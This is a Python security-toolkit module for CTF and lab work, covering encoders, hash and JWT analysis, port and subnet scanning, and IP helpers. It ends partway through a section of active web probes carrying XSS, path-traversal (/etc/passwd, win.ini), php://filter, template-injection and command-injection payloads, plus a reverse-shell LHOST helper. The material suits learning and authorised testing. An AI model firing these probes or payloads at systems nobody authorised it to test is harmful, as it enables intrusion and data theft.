"""Security toolkit (Module: Security).

A self-contained, offline, standard-library-only kit of everyday cyber-security
utilities for a student / CTF player: encoders & crypto, web/appsec helpers,
network recon, and CTF cipher solving. Exposed to the UI via `Api.sec_*` methods
and (for the safe, read-only ones) to the chat agent as tools.

Design rules:
- **Stdlib only.** The shipped app is a frozen PyInstaller build; adding deps
  means re-bundling. Everything here uses the standard library so it Just Works.
- **Offline.** Nothing phones home. The recon tools DO open outbound sockets to
  the host/target you give them — that is the tool doing its job, initiated by
  you, not the app leaking data.
- **Authorized use only.** The active-network tools (port scan, network map,
  anything that connects to a target) are for your own lab, CTF boxes, or hosts
  you are explicitly authorized to test. The UI repeats this; the caps below
  make casual misuse hard (bounded port counts / host counts / timeouts).

Every function returns a JSON-friendly dict with an "ok" flag so the bridge can
render success or a clean error without raising across the pywebview boundary.
"""
from __future__ import annotations

import base64
import binascii
import codecs
import concurrent.futures as _cf
import hashlib
import hmac
import html as _html
import ipaddress
import json
import math
import re
import secrets
import socket
import ssl
import string
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request

# ---------------------------------------------------------------------------
# Caps — keep the active-network tools well-behaved and non-weaponizable.
# ---------------------------------------------------------------------------
MAX_SCAN_PORTS = 1024        # most ports a single port_scan call will probe
MAX_MAP_HOSTS = 256          # biggest subnet net_map will walk (a /24)
SCAN_WORKERS = 100           # concurrent socket connects
DEFAULT_CONNECT_TIMEOUT = 0.6
HTTP_TIMEOUT = 15
HTTP_MAX_BYTES = 200_000

COMMON_PORTS = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 389, 443, 445, 465,
                587, 993, 995, 1433, 1521, 2049, 3306, 3389, 5432, 5900, 6379,
                8000, 8080, 8443, 9200, 11211, 27017]


def _ok(**kw):
    return {"ok": True, **kw}


def _err(msg):
    return {"ok": False, "error": str(msg)}


# ===========================================================================
# Encoding / decoding
# ===========================================================================
def _b64url_pad(s: str) -> str:
    return s + "=" * (-len(s) % 4)


def encode(text: str, scheme: str) -> dict:
    """Encode text into a scheme. scheme: base64, base64url, hex, url, html, rot13."""
    try:
        t = text or ""
        raw = t.encode("utf-8")
        if scheme == "base64":
            out = base64.b64encode(raw).decode()
        elif scheme == "base64url":
            out = base64.urlsafe_b64encode(raw).decode().rstrip("=")
        elif scheme == "base32":
            out = base64.b32encode(raw).decode()
        elif scheme == "hex":
            out = raw.hex()
        elif scheme == "url":
            out = urllib.parse.quote(t, safe="")
        elif scheme == "html":
            out = _html.escape(t)
        elif scheme == "rot13":
            out = codecs.encode(t, "rot_13")
        elif scheme == "rot47":
            out = _rot47(t)
        elif scheme == "base85":
            out = base64.b85encode(raw).decode()
        elif scheme == "base58":
            out = _b58encode(raw)
        elif scheme == "base62":
            out = _b62encode(raw)
        else:
            return _err(f"unknown scheme: {scheme}")
        return _ok(scheme=scheme, result=out)
    except Exception as e:
        return _err(e)


def decode(text: str, scheme: str) -> dict:
    """Decode text from a scheme. scheme: base64, base64url, base32, hex, url, html, rot13."""
    try:
        t = (text or "").strip()
        if scheme == "base64":
            out = base64.b64decode(_b64url_pad(t)).decode("utf-8", "replace")
        elif scheme == "base64url":
            out = base64.urlsafe_b64decode(_b64url_pad(t)).decode("utf-8", "replace")
        elif scheme == "base32":
            out = base64.b32decode(t, casefold=True).decode("utf-8", "replace")
        elif scheme == "hex":
            out = bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", t)).decode("utf-8", "replace")
        elif scheme == "url":
            out = urllib.parse.unquote(t)
        elif scheme == "html":
            out = _html.unescape(t)
        elif scheme == "rot13":
            out = codecs.decode(t, "rot_13")
        elif scheme == "rot47":
            out = _rot47(t)
        elif scheme == "base85":
            out = base64.b85decode(t).decode("utf-8", "replace")
        elif scheme == "base58":
            out = _b58decode(t).decode("utf-8", "replace")
        elif scheme == "base62":
            out = _b62decode(t).decode("utf-8", "replace")
        else:
            return _err(f"unknown scheme: {scheme}")
        return _ok(scheme=scheme, result=out)
    except Exception as e:
        return _err(e)


# ===========================================================================
# Hashing / HMAC
# ===========================================================================
def hash_text(text: str, algos: list | None = None) -> dict:
    """Hash text with several algorithms at once."""
    try:
        raw = (text or "").encode("utf-8")
        algos = algos or ["md5", "sha1", "sha256", "sha512"]
        out = {}
        for a in algos:
            a = a.lower()
            if a in hashlib.algorithms_available:
                try:
                    out[a] = hashlib.new(a, raw).hexdigest()
                except Exception:
                    pass
        return _ok(digests=out)
    except Exception as e:
        return _err(e)


def hmac_sign(text: str, key: str, algo: str = "sha256") -> dict:
    try:
        mac = hmac.new((key or "").encode(), (text or "").encode(), algo.lower())
        return _ok(algo=algo, hex=mac.hexdigest(),
                   base64=base64.b64encode(mac.digest()).decode())
    except Exception as e:
        return _err(e)


def hash_identify(value: str) -> dict:
    """Guess what kind of hash a string is, from its length and alphabet."""
    v = (value or "").strip()
    cands = []
    if re.fullmatch(r"\$2[aby]\$\d\d\$[./A-Za-z0-9]{53}", v):
        cands.append("bcrypt")
    if re.fullmatch(r"\$6\$[^$]+\$[./A-Za-z0-9]+", v):
        cands.append("sha512crypt ($6$)")
    if re.fullmatch(r"\$5\$[^$]+\$[./A-Za-z0-9]+", v):
        cands.append("sha256crypt ($5$)")
    if re.fullmatch(r"\$1\$[^$]+\$[./A-Za-z0-9]{22}", v):
        cands.append("md5crypt ($1$)")
    if re.fullmatch(r"[0-9a-fA-F]+", v):
        by_len = {32: ["MD5", "NTLM", "MD4"], 40: ["SHA-1"], 56: ["SHA-224"],
                  64: ["SHA-256"], 96: ["SHA-384"], 128: ["SHA-512"],
                  16: ["MySQL<4.1", "CRC/half-MD5"]}
        cands += by_len.get(len(v), [])
    if re.fullmatch(r"[A-Za-z0-9+/]+={0,2}", v) and len(v) % 4 == 0:
        cands.append("Base64 (not a hash — try Decode)")
    return _ok(value=v, length=len(v), candidates=cands or ["unknown"])


# ===========================================================================
# JWT
# ===========================================================================
def jwt_decode(token: str) -> dict:
    """Decode (NOT verify) a JWT and flag common weaknesses — ties into the kinds
    of JWT issues a web pentest turns up (alg:none, symmetric signing, no exp)."""
    try:
        parts = (token or "").strip().split(".")
        if len(parts) < 2:
            return _err("Not a JWT (expected header.payload.signature).")
        header = json.loads(base64.urlsafe_b64decode(_b64url_pad(parts[0])))
        payload = json.loads(base64.urlsafe_b64decode(_b64url_pad(parts[1])))
        warnings = []
        alg = str(header.get("alg", "")).lower()
        if alg == "none":
            warnings.append("alg=none — signature not checked; token can be forged.")
        if alg.startswith("hs"):
            warnings.append("HMAC (symmetric) signing — forgeable if the secret is weak/known.")
        now = int(time.time())
        times = {}
        for k in ("exp", "iat", "nbf", "auth_time"):
            if isinstance(payload.get(k), (int, float)):
                times[k] = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime(payload[k]))
        if "exp" not in payload:
            warnings.append("No exp claim — token may never expire.")
        elif isinstance(payload.get("exp"), (int, float)) and payload["exp"] < now:
            warnings.append("Token is EXPIRED.")
        for sensitive in ("password", "pwd", "pass", "secret", "hash"):
            if any(sensitive in str(k).lower() for k in payload):
                warnings.append(f"Payload contains a '{sensitive}'-like claim — sensitive data in a readable token.")
        return _ok(header=header, payload=payload, readable_times=times,
                   signature_present=len(parts) >= 3 and bool(parts[2]),
                   warnings=warnings)
    except Exception as e:
        return _err(f"Could not decode: {e}")


# ===========================================================================
# Crypto playground: XOR, entropy, password tools
# ===========================================================================
def xor_cipher(text: str, key: str) -> dict:
    try:
        if not key:
            return _err("A key is required.")
        data = (text or "").encode("utf-8", "replace")
        k = key.encode()
        out = bytes(b ^ k[i % len(k)] for i, b in enumerate(data))
        return _ok(hex=out.hex(), base64=base64.b64encode(out).decode(),
                   text=out.decode("utf-8", "replace"))
    except Exception as e:
        return _err(e)


def shannon_entropy(text: str) -> dict:
    """Shannon entropy in bits/char — high (~4+) suggests random/encrypted/encoded."""
    t = text or ""
    if not t:
        return _ok(bits_per_char=0.0, note="empty")
    counts = {}
    for ch in t:
        counts[ch] = counts.get(ch, 0) + 1
    n = len(t)
    ent = abs(-sum((c / n) * math.log2(c / n) for c in counts.values()))
    note = ("looks random / encrypted / compressed" if ent > 3.5
            else "looks like structured text")
    return _ok(bits_per_char=round(ent, 3), length=n, unique_chars=len(counts), note=note)


def password_strength(pw: str) -> dict:
    """Rough strength: charset-based entropy + a crack-time estimate at 1e10 guesses/s."""
    p = pw or ""
    if not p:
        return _err("empty")
    pool = 0
    if any(c in string.ascii_lowercase for c in p):
        pool += 26
    if any(c in string.ascii_uppercase for c in p):
        pool += 26
    if any(c in string.digits for c in p):
        pool += 10
    if any(c in string.punctuation for c in p):
        pool += len(string.punctuation)
    if any(ord(c) > 127 for c in p):
        pool += 100
    bits = len(p) * math.log2(pool) if pool else 0
    guesses = 2 ** bits / 2
    secs = guesses / 1e10
    label = ("very weak" if bits < 28 else "weak" if bits < 36 else
             "reasonable" if bits < 60 else "strong" if bits < 128 else "very strong")
    return _ok(length=len(p), charset_size=pool, entropy_bits=round(bits, 1),
               rating=label, est_crack_time=_human_time(secs))


def _human_time(secs: float) -> str:
    if secs < 1:
        return "instant"
    units = [("years", 31536000), ("days", 86400), ("hours", 3600),
             ("minutes", 60), ("seconds", 1)]
    for name, size in units:
        if secs >= size:
            v = secs / size
            if name == "years" and v > 1e6:
                return f"{v:.1e} years"
            return f"{v:.1f} {name}"
    return "instant"


_WORDS = ("able acid aged army atom aunt baby band bank barn bath beam bean bear bell bird "
          "blue boat bold bone book boot born boss both bulk bush calm camp card care cash "
          "cave cell chef chin city clay clip club coal coat code coin cold cook cool copy "
          "core corn crew crop dark data dawn deal deer desk dial dirt dish dock door dose "
          "dove draw drum dual duck dust duty earn east easy edge fair fall farm fast fern "
          "film fire fish flag flax flow folk font food foot fork fort frog fuel fund gage "
          "gain gate gear gift girl glad glen goat gold golf good gray grid grip gulf hall "
          "hand hare hawk haze head heat herb hero hill hint hive hold hope horn host hour").split()


def gen_passphrase(words: int = 4, sep: str = "-") -> dict:
    try:
        n = max(3, min(12, int(words)))
        chosen = [secrets.choice(_WORDS) for _ in range(n)]
        chosen[secrets.randbelow(n)] += str(secrets.randbelow(100))
        return _ok(passphrase=(sep or "-").join(chosen))
    except Exception as e:
        return _err(e)


def gen_password(length: int = 20, upper=True, lower=True, digits=True, symbols=True) -> dict:
    try:
        n = max(6, min(128, int(length)))
        pool = ""
        if lower:
            pool += string.ascii_lowercase
        if upper:
            pool += string.ascii_uppercase
        if digits:
            pool += string.digits
        if symbols:
            pool += "!@#$%^&*()-_=+[]{};:,.?/"
        if not pool:
            return _err("pick at least one character class")
        return _ok(password="".join(secrets.choice(pool) for _ in range(n)))
    except Exception as e:
        return _err(e)


# ===========================================================================
# CTF cipher solver (deterministic — no model needed)
# ===========================================================================
def cipher_solve(text: str) -> dict:
    """Throw common classical ciphers at a string and show candidate plaintexts."""
    t = text or ""
    res = {}
    # Caesar / ROT: all 25 shifts
    caesar = []
    for shift in range(1, 26):
        out = "".join(
            chr((ord(c) - base + shift) % 26 + base) if c.isalpha()
            else c for c, base in ((c, 65 if c.isupper() else 97) for c in t))
        caesar.append({"shift": shift, "text": out})
    res["caesar"] = caesar
    # Atbash
    res["atbash"] = "".join(
        chr((25 - (ord(c) - base)) + base) if c.isalpha()
        else c for c, base in ((c, 65 if c.isupper() else 97) for c in t))
    # Morse
    res["morse"] = _morse_decode(t)
    # Auto base decode guesses
    guesses = []
    for scheme in ("base64", "base32", "hex"):
        d = decode(t, scheme)
        if d.get("ok") and d["result"] and d["result"].isprintable():
            guesses.append({"scheme": scheme, "text": d["result"]})
    res["base_guesses"] = guesses
    return _ok(**res)


_MORSE = {
    ".-": "A", "-...": "B", "-.-.": "C", "-..": "D", ".": "E", "..-.": "F",
    "--.": "G", "....": "H", "..": "I", ".---": "J", "-.-": "K", ".-..": "L",
    "--": "M", "-.": "N", "---": "O", ".--.": "P", "--.-": "Q", ".-.": "R",
    "...": "S", "-": "T", "..-": "U", "...-": "V", ".--": "W", "-..-": "X",
    "-.--": "Y", "--..": "Z", "-----": "0", ".----": "1", "..---": "2",
    "...--": "3", "....-": "4", ".....": "5", "-....": "6", "--...": "7",
    "---..": "8", "----.": "9",
}


def _morse_decode(t: str) -> str:
    if not re.fullmatch(r"[.\-/ ]+", t.strip() or "x"):
        return ""
    words = t.strip().split("/")
    out = []
    for w in words:
        out.append("".join(_MORSE.get(sym, "?") for sym in w.split()))
    return " ".join(out).strip()


# ===========================================================================
# Web / appsec
# ===========================================================================
_SEC_HEADERS = {
    "content-security-policy": "Controls which resources can load (anti-XSS).",
    "strict-transport-security": "Forces HTTPS (HSTS).",
    "x-frame-options": "Anti-clickjacking (or use CSP frame-ancestors).",
    "x-content-type-options": "Stops MIME sniffing (should be nosniff).",
    "referrer-policy": "Limits referrer leakage.",
    "permissions-policy": "Restricts powerful browser features.",
}


def _open_url(method, url, headers, body, timeout):
    ctx = ssl.create_default_context()
    data = body.encode() if isinstance(body, str) and body else (body or None)
    req = urllib.request.Request(url, data=data, method=(method or "GET").upper())
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    return urllib.request.urlopen(req, timeout=timeout, context=ctx)


def http_request(method: str = "GET", url: str = "", headers: dict | None = None,
                 body: str = "", timeout: int = HTTP_TIMEOUT) -> dict:
    """Mini HTTP repeater: send an arbitrary request and show the raw response.
    Authorized targets only."""
    if not url:
        return _err("url required")
    if not re.match(r"https?://", url):
        url = "http://" + url
    try:
        t0 = time.time()
        try:
            resp = _open_url(method, url, headers, body, min(int(timeout or HTTP_TIMEOUT), 60))
        except urllib.error.HTTPError as he:
            resp = he  # HTTPError is a response too (4xx/5xx) — inspect it
        raw = resp.read(HTTP_MAX_BYTES)
        ms = int((time.time() - t0) * 1000)
        hdrs = {k: v for k, v in resp.headers.items()}
        return _ok(status=resp.status, reason=getattr(resp, "reason", ""),
                   elapsed_ms=ms, headers=hdrs,
                   body=raw.decode("utf-8", "replace"),
                   truncated=len(raw) >= HTTP_MAX_BYTES)
    except Exception as e:
        return _err(e)


def security_headers(url: str) -> dict:
    """Fetch a URL and grade its security-relevant response headers + cookie flags."""
    if not url:
        return _err("url required")
    if not re.match(r"https?://", url):
        url = "https://" + url
    try:
        try:
            resp = _open_url("GET", url, None, None, HTTP_TIMEOUT)
        except urllib.error.HTTPError as he:
            resp = he
        present, missing = {}, []
        lower = {k.lower(): v for k, v in resp.headers.items()}
        for h, why in _SEC_HEADERS.items():
            if h in lower:
                present[h] = lower[h]
            else:
                missing.append({"header": h, "why": why})
        cookies = _cookie_flags(resp.headers.get_all("set-cookie") or [])
        score = len(present)
        grade = ["F", "E", "D", "C", "B", "A", "A+"][min(score, 6)]
        return _ok(url=url, grade=grade, present=present, missing=missing, cookies=cookies)
    except Exception as e:
        return _err(e)


def _cookie_flags(set_cookies: list) -> list:
    out = []
    for c in set_cookies:
        low = c.lower()
        name = c.split("=", 1)[0].strip()
        flags = []
        if "httponly" not in low:
            flags.append("missing HttpOnly")
        if "secure" not in low:
            flags.append("missing Secure")
        if "samesite" not in low:
            flags.append("missing SameSite")
        out.append({"name": name, "issues": flags or ["ok"]})
    return out


def cookie_analyze(header_value: str) -> dict:
    """Analyze one or more Set-Cookie header lines pasted by the user."""
    lines = [l for l in re.split(r"\r?\n", header_value or "") if l.strip()]
    if not lines:
        return _err("paste one or more Set-Cookie lines")
    return _ok(cookies=_cookie_flags(lines))


# ===========================================================================
# Network recon  (authorized targets only; bounded)
# ===========================================================================
def _resolve(host: str) -> str:
    return socket.gethostbyname(host)


def dns_lookup(host: str) -> dict:
    """Forward + reverse DNS via the stdlib resolver (A/AAAA + PTR)."""
    host = (host or "").strip()
    if not host:
        return _err("host required")
    try:
        infos = socket.getaddrinfo(host, None)
        addrs = sorted({i[4][0] for i in infos})
        ptrs = {}
        for a in addrs:
            try:
                ptrs[a] = socket.gethostbyaddr(a)[0]
            except Exception:
                ptrs[a] = None
        return _ok(host=host, addresses=addrs, reverse=ptrs)
    except Exception as e:
        return _err(e)


def tls_cert(host: str, port: int = 443) -> dict:
    """Inspect a server's TLS certificate (subject, issuer, SANs, validity)."""
    host = (host or "").strip()
    if not host:
        return _err("host required")
    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((host, int(port)), timeout=8) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as ss:
                cert = ss.getpeercert()
                proto = ss.version()
        subject = {k: v for t in cert.get("subject", []) for k, v in t}
        issuer = {k: v for t in cert.get("issuer", []) for k, v in t}
        sans = [v for typ, v in cert.get("subjectAltName", []) if typ == "DNS"]
        not_after = cert.get("notAfter")
        days_left = None
        if not_after:
            try:
                exp = ssl.cert_time_to_seconds(not_after)
                days_left = int((exp - time.time()) / 86400)
            except Exception:
                pass
        return _ok(host=host, port=int(port), tls_version=proto,
                   subject=subject, issuer=issuer, sans=sans,
                   not_before=cert.get("notBefore"), not_after=not_after,
                   days_until_expiry=days_left)
    except Exception as e:
        return _err(e)


def _parse_ports(spec: str) -> list:
    """Parse '22,80,443' or '1-1024' or 'common' into a bounded, de-duped list."""
    spec = (spec or "").strip().lower()
    if not spec or spec == "common":
        return COMMON_PORTS[:]
    ports = set()
    for part in spec.split(","):
        part = part.strip()
        if "-" in part:
            a, _, b = part.partition("-")
            try:
                lo, hi = int(a), int(b)
                ports.update(range(max(1, lo), min(65535, hi) + 1))
            except ValueError:
                continue
        elif part.isdigit():
            p = int(part)
            if 1 <= p <= 65535:
                ports.add(p)
    return sorted(ports)


def _service(port: int) -> str:
    try:
        return socket.getservbyport(port)
    except Exception:
        return ""


def _probe(host: str, port: int, timeout: float) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except Exception:
        return False


def port_scan(host: str, ports: str = "common", timeout: float = DEFAULT_CONNECT_TIMEOUT) -> dict:
    """TCP connect-scan of a single host. Bounded to MAX_SCAN_PORTS. Authorized use only."""
    host = (host or "").strip()
    if not host:
        return _err("host required")
    plist = _parse_ports(ports)
    if not plist:
        return _err("no valid ports")
    if len(plist) > MAX_SCAN_PORTS:
        return _err(f"too many ports ({len(plist)}); cap is {MAX_SCAN_PORTS}. Narrow the range.")
    try:
        ip = _resolve(host)
    except Exception as e:
        return _err(f"cannot resolve {host}: {e}")
    to = max(0.1, min(float(timeout or DEFAULT_CONNECT_TIMEOUT), 5.0))
    open_ports = []
    with _cf.ThreadPoolExecutor(max_workers=SCAN_WORKERS) as ex:
        futs = {ex.submit(_probe, ip, p, to): p for p in plist}
        for f in _cf.as_completed(futs):
            p = futs[f]
            try:
                if f.result():
                    open_ports.append({"port": p, "service": _service(p)})
            except Exception:
                pass
    open_ports.sort(key=lambda x: x["port"])
    return _ok(host=host, ip=ip, scanned=len(plist), open=open_ports)


def ip_info(target: str) -> dict:
    """Resolve + classify an IP/host (version, public/private/reserved) with reverse DNS."""
    target = (target or "").strip()
    if not target:
        return _err("ip or host required")
    try:
        ip = target if _is_ip(target) else _resolve(target)
        obj = ipaddress.ip_address(ip)
        rev = None
        try:
            rev = socket.gethostbyaddr(ip)[0]
        except Exception:
            pass
        return _ok(input=target, ip=ip, version=obj.version,
                   is_private=obj.is_private, is_global=obj.is_global,
                   is_loopback=obj.is_loopback, is_reserved=obj.is_reserved,
                   is_multicast=obj.is_multicast, reverse_dns=rev)
    except Exception as e:
        return _err(e)


def _is_ip(s: str) -> bool:
    try:
        ipaddress.ip_address(s)
        return True
    except ValueError:
        return False


def cidr_calc(cidr: str) -> dict:
    """Subnet math for a CIDR like 192.168.1.0/24."""
    try:
        net = ipaddress.ip_network((cidr or "").strip(), strict=False)
        hosts = list(net.hosts())
        return _ok(network=str(net.network_address), netmask=str(net.netmask),
                   wildcard=str(net.hostmask), broadcast=str(net.broadcast_address),
                   prefix=net.prefixlen, total_addresses=net.num_addresses,
                   usable_hosts=len(hosts),
                   first_host=str(hosts[0]) if hosts else None,
                   last_host=str(hosts[-1]) if hosts else None,
                   is_private=net.is_private)
    except Exception as e:
        return _err(e)


def net_map(cidr: str, ports: str = "common", timeout: float = DEFAULT_CONNECT_TIMEOUT) -> dict:
    """Lightweight network mapper: find live hosts in a subnet (by TCP-probing common
    ports) and report their open ports. Bounded to a /24. Authorized networks only."""
    try:
        net = ipaddress.ip_network((cidr or "").strip(), strict=False)
    except Exception as e:
        return _err(f"bad CIDR: {e}")
    hosts = list(net.hosts()) or [net.network_address]
    if len(hosts) > MAX_MAP_HOSTS:
        return _err(f"subnet too big ({len(hosts)} hosts); cap is {MAX_MAP_HOSTS} (use /24 or smaller).")
    plist = _parse_ports(ports)
    if len(plist) > 64:
        return _err("too many ports for a sweep; use 'common' or a short list (<=64).")
    to = max(0.1, min(float(timeout or DEFAULT_CONNECT_TIMEOUT), 3.0))
    live = []

    def scan_host(ip):
        found = []
        for p in plist:
            if _probe(ip, p, to):
                found.append({"port": p, "service": _service(p)})
        if found:
            rev = None
            try:
                rev = socket.gethostbyaddr(ip)[0]
            except Exception:
                pass
            return {"ip": ip, "hostname": rev, "open": found}
        return None

    with _cf.ThreadPoolExecutor(max_workers=SCAN_WORKERS) as ex:
        for res in ex.map(lambda h: scan_host(str(h)), hosts):
            if res:
                live.append(res)
    live.sort(key=lambda x: ipaddress.ip_address(x["ip"]))
    return _ok(cidr=str(net), hosts_scanned=len(hosts), ports_per_host=len(plist),
               live_hosts=live, live_count=len(live))


# ===========================================================================
# "IP puller" — your own addresses / LHOST, and pulling IPs out of text
# ===========================================================================
def _src_ip_for(dest: str, port: int = 80) -> str | None:
    """The local source IP the OS would use to reach `dest` (no packets sent —
    a connected UDP socket just resolves the route). This is how you grab your
    VPN/tun0 address: the source IP for an HTB target IS your LHOST."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dest, port))
        return s.getsockname()[0]
    except Exception:
        return None
    finally:
        s.close()


def my_ip(target: str = "") -> dict:
    """Pull your own IPs: the default-route source IP, every local interface
    address (VPN/tun flagged), and — if you give a target — the exact LHOST the
    OS would use to reach it (what to put in a reverse shell)."""
    info = {"hostname": socket.gethostname()}
    info["default_outbound_ip"] = _src_ip_for("8.8.8.8")

    tgt = (target or "").strip()
    if tgt:
        try:
            tip = tgt if _is_ip(tgt) else _resolve(tgt)
            info["lhost_for_target"] = {"target": tgt, "resolved": tip,
                                        "source_ip": _src_ip_for(tip),
                                        "note": "use source_ip as LHOST for a reverse shell from this target"}
        except Exception as e:
            info["lhost_for_target"] = {"target": tgt, "error": str(e)}

    # Full per-interface list (Windows): names let you spot the VPN/tun adapter.
    ifaces = []
    try:
        out = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             "Get-NetIPAddress | Select-Object IPAddress,InterfaceAlias,AddressFamily | ConvertTo-Json -Compress"],
            capture_output=True, text=True, timeout=8, creationflags=0x08000000)  # CREATE_NO_WINDOW
        data = json.loads(out.stdout or "[]")
        if isinstance(data, dict):
            data = [data]
        for d in data:
            ip = (d.get("IPAddress") or "").split("%")[0]  # strip zone id on IPv6
            alias = d.get("InterfaceAlias") or ""
            if not ip or ip.startswith("169.254") or ip in ("127.0.0.1", "::1"):
                continue
            vpn = any(k in alias.lower() for k in ("tun", "tap", "wg", "vpn", "htb", "openvpn", "wireguard", "tailscale"))
            ifaces.append({"ip": ip, "interface": alias, "likely_vpn": vpn})
    except Exception:
        pass
    if not ifaces:  # fallback: whatever the resolver knows
        try:
            seen = set()
            for fam, *_r, sa in socket.getaddrinfo(socket.gethostname(), None):
                ip = sa[0].split("%")[0]
                if ip not in seen:
                    seen.add(ip)
                    ifaces.append({"ip": ip, "interface": "",
                                   "family": "IPv6" if fam == socket.AF_INET6 else "IPv4"})
        except Exception:
            pass
    info["interfaces"] = ifaces
    return _ok(**info)


_IP_ECHO_V4 = ["https://api.ipify.org", "https://ipv4.icanhazip.com", "https://ifconfig.me/ip"]
_IP_ECHO_V6 = ["https://api6.ipify.org", "https://ipv6.icanhazip.com"]


def public_ip() -> dict:
    """Pull your EXTERNAL (public) IP — the address the internet sees. ONLINE: makes
    an outbound HTTPS request to a public IP-echo service (tries several)."""
    def _fetch(url):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "curl/8"})
            with urllib.request.urlopen(req, timeout=8) as r:
                ip = r.read(128).decode("utf-8", "replace").strip()
            return ip if _is_ip(ip) else None
        except Exception:
            return None

    v4 = None
    for u in _IP_ECHO_V4:
        v4 = _fetch(u)
        if v4 and "." in v4:
            break
        v4 = None
    v6 = None
    for u in _IP_ECHO_V6:
        cand = _fetch(u)
        if cand and ":" in cand:
            v6 = cand
            break
    if not v4 and not v6:
        return _err("no internet, or all public IP-echo services are unreachable")
    return _ok(public_ipv4=v4, public_ipv6=v6,
               note="your external IP as seen from the internet (sent an outbound request)")


def connections(kind: str = "established") -> dict:
    """List YOUR OWN machine's active TCP connections (netstat-style) and the
    process behind each — which remote hosts your software is talking to. Read-only,
    your data only. NOTE: voice/VoIP uses UDP, which is connectionless, so the OS
    does not record the remote peer — a call's audio peer will NOT appear here; that
    needs a packet capture (e.g. Wireshark). See the 'voip-webrtc' cheat-sheet."""
    ps = (
        "Get-NetTCPConnection -State Established -ErrorAction SilentlyContinue | "
        "ForEach-Object { $p=(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).ProcessName; "
        "[PSCustomObject]@{laddr=$_.LocalAddress;lport=$_.LocalPort;raddr=$_.RemoteAddress;rport=$_.RemotePort;proc=$p} } | "
        "ConvertTo-Json -Compress"
    )
    try:
        out = subprocess.run(["powershell", "-NoProfile", "-Command", ps],
                             capture_output=True, text=True, timeout=10, creationflags=0x08000000)
        data = json.loads(out.stdout or "[]")
        if isinstance(data, dict):
            data = [data]
    except Exception as e:
        return _err(e)
    conns = []
    for d in data:
        raddr = (d.get("raddr") or "").split("%")[0]
        if raddr.startswith("127.") or raddr in ("::1", "0.0.0.0", "::", ""):
            continue
        conns.append({"process": d.get("proc") or "?", "remote_ip": raddr,
                      "remote_port": d.get("rport"), "local_port": d.get("lport")})
    conns.sort(key=lambda c: ((c["process"] or "").lower(), c["remote_ip"]))
    return _ok(count=len(conns), connections=conns,
               note="established TCP only — UDP voice peers are not OS-tracked; use a packet capture to see those")


# ===========================================================================
# PACK 9 — More active web tests (panel-only, AUTHORISED USE ONLY)
# ===========================================================================
def xss_test(url: str, param: str, method: str = "GET") -> dict:
    """Reflected-XSS probe: inject a unique marker with HTML metachars and see if it
    comes back unencoded. Authorised targets only."""
    if not url or not param:
        return _err("url and param required")
    token = "xss" + secrets.token_hex(3)
    probes = ["<%s>" % token, '"><%s>' % token, "'><%s>" % token,
              "<img src=x onerror=%s>" % token]
    findings = []
    try:
        for p in probes:
            _, text, _ = _http_send(method, url, {param: p}, 10)
            if p in text:
                findings.append({"payload": p, "signal": "reflected raw (unencoded) — likely XSS"})
            elif token in text:
                findings.append({"payload": p, "signal": "marker reflected but metachars encoded/stripped — check context"})
        raw = any("raw" in f["signal"] for f in findings)
        return _ok(url=url, param=param, findings=findings,
                   verdict=("reflected XSS likely — verify in a browser" if raw
                            else "marker reflected (encoded) — manual check" if findings
                            else "no reflection detected"))
    except Exception as e:
        return _err(e)


def lfi_test(url: str, param: str, method: str = "GET") -> dict:
    """Local file inclusion / path traversal probe. Flags /etc/passwd, win.ini and
    php://filter source leaks. Authorised targets only."""
    if not url or not param:
        return _err("url and param required")
    payloads = ["../../../../../../etc/passwd", "....//....//....//....//etc/passwd",
                "/etc/passwd", "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
                "../../../../../../windows/win.ini",
                "php://filter/convert.base64-encode/resource=index.php"]
    findings = []
    try:
        for p in payloads:
            _, text, _ = _http_send(method, url, {param: p}, 10)
            low = text.lower()
            if re.search(r"root:.*?:0:0:", text):
                findings.append({"payload": p, "signal": "/etc/passwd contents returned (LFI)"})
            elif "[extensions]" in low or "for 16-bit app support" in low:
                findings.append({"payload": p, "signal": "win.ini contents returned (LFI)"})
            elif p.startswith("php://"):
                m = re.search(r"[A-Za-z0-9+/]{60,}={0,2}", text)
                if m:
                    findings.append({"payload": p, "signal": "long base64 blob — possible source leak via php filter"})
        return _ok(url=url, param=param, findings=findings,
                   verdict="LFI/path-traversal likely" if findings else "no LFI signal")
    except Exception as e:
        return _err(e)


def ssti_test(url: str, param: str, method: str = "GET") -> dict:
    """Server-side template injection probe. Injects maths per engine and looks for the
    evaluated result. Authorised targets only."""
    if not url or not param:
        return _err("url and param required")
    marker = 1337 * 1337  # 1787569 — distinctive, unlikely by chance
    payloads = {"{{1337*1337}}": "Jinja2/Twig", "${1337*1337}": "FreeMarker / JSP-EL",
                "#{1337*1337}": "Ruby / Thymeleaf", "<%= 1337*1337 %>": "ERB (Ruby)",
                "*{1337*1337}": "Thymeleaf", "{1337*1337}": "generic"}
    findings = []
    try:
        for p, engine in payloads.items():
            _, text, _ = _http_send(method, url, {param: p}, 10)
            if str(marker) in text:
                findings.append({"payload": p, "engine": engine, "signal": "evaluated to %d — SSTI" % marker})
        return _ok(url=url, param=param, findings=findings,
                   verdict="SSTI confirmed — try an RCE payload for that engine" if findings else "no template evaluation detected")
    except Exception as e:
        return _err(e)


def cmdi_test(url: str, param: str, method: str = "GET") -> dict:
    """Command-injection probe: output-based (echo a token) then time-based (sleep).
    Authorised targets only."""
    if not url or not param:
        return _err("url and param required")
    token = secrets.token_hex(4)
    findings = []
    try:
        for p in ["; echo %s" % token, "| echo %s" % token, "& echo %s" % token,
                  "`echo %s`" % token, "$(echo %s)" % token]:
            _, text, _ = _http_send(method, url, {param: "1" + p}, 10)
            if token in text:
                findings.append({"payload": p, "type": "output-based", "signal": "echoed token reflected"})
        for p in ["; sleep 5", "| sleep 5", "`sleep 5`", "& ping -c 5 127.0.0.1"]:
            t0 = time.time()
